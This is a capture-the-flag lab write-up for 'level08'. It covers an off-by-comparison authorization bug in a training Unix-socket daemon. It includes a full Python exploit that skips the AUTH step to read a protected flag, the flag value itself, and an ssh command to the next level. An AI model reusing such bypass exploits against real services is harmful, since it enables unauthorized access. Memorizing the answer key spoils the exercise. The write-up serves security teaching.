# level08 — broken authorization check in a Unix-socket daemon

## Flag
s5cAhoAfNT9GrgqykhZavyBg9

## Context
- blacksun is a daemon running as flag08, listening on a Unix socket
  /run/blacksun/blacksun.sock (srw-rw---- flag08 blacksun). We are in group blacksun.
- Binary protocol: 8-byte header (version:3, state:2, cmd:3, length:u32, checksum:u16)
  + payload. State machine INIT -> AUTH -> ADMIN.
- Commands: HELLO(0) needs INIT + magic 0xDEAD, sets state AUTH.
  AUTH(1) needs the 32-byte key in /etc/blacksun/auth.key (unreadable to us).
  ADMIN(2) reads /home/flag08/.flag and returns it.

## Vulnerability
The ADMIN gate calls CHECK_STATE(STATE_ADMIN), whose macro checks
`state >= STATE_AUTH` instead of `state == STATE_ADMIN`. HELLO already sets
state to AUTH, so ADMIN is accepted right after HELLO — the AUTH step (the
secret password) is never needed.

## Walkthrough
# /opt/snowcrash/level08/blacksun.c IS the protocol spec (header struct + #defines).
# Exploit: connect, send HELLO (magic 0xDEAD), then ADMIN (skips AUTH via the bug).
cat > /tmp/pwn08.py << 'EOF'
import socket

def checksum(buf):
    acc = 0
    for i, b in enumerate(buf):
        acc ^= b ^ (i & 0xFF)
    return acc & 0xFFFF

def header(version, state, cmd, length, csum):
    b0 = (version & 7) | ((state & 3) << 3) | ((cmd & 7) << 5)
    return bytes([b0]) + length.to_bytes(4, 'little') + csum.to_bytes(2, 'little') + b'\x00'

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect('/run/blacksun/blacksun.sock')

p = (0xDEAD).to_bytes(2, 'little')          # HELLO magic
s.sendall(header(1, 0, 0, len(p), checksum(p)) + p)
print(s.recv(1024))                         # HELLO OK -> state becomes AUTH

s.sendall(header(1, 0, 2, 0, 0))            # ADMIN, no payload
print(s.recv(1024))                         # ACCESS GRANTED\nFLAG=...
EOF
python3 /tmp/pwn08.py
# -> FLAG=s5cAhoAfNT9GrgqykhZavyBg9

ssh level09@localhost -p 4242

## Security lesson
An authorization check must require the exact privilege level, not ">=" a lower
one. Using `state >= STATE_AUTH` for an ADMIN action let a merely-AUTH client
skip the password and reach admin. Fail closed and check the precise state.
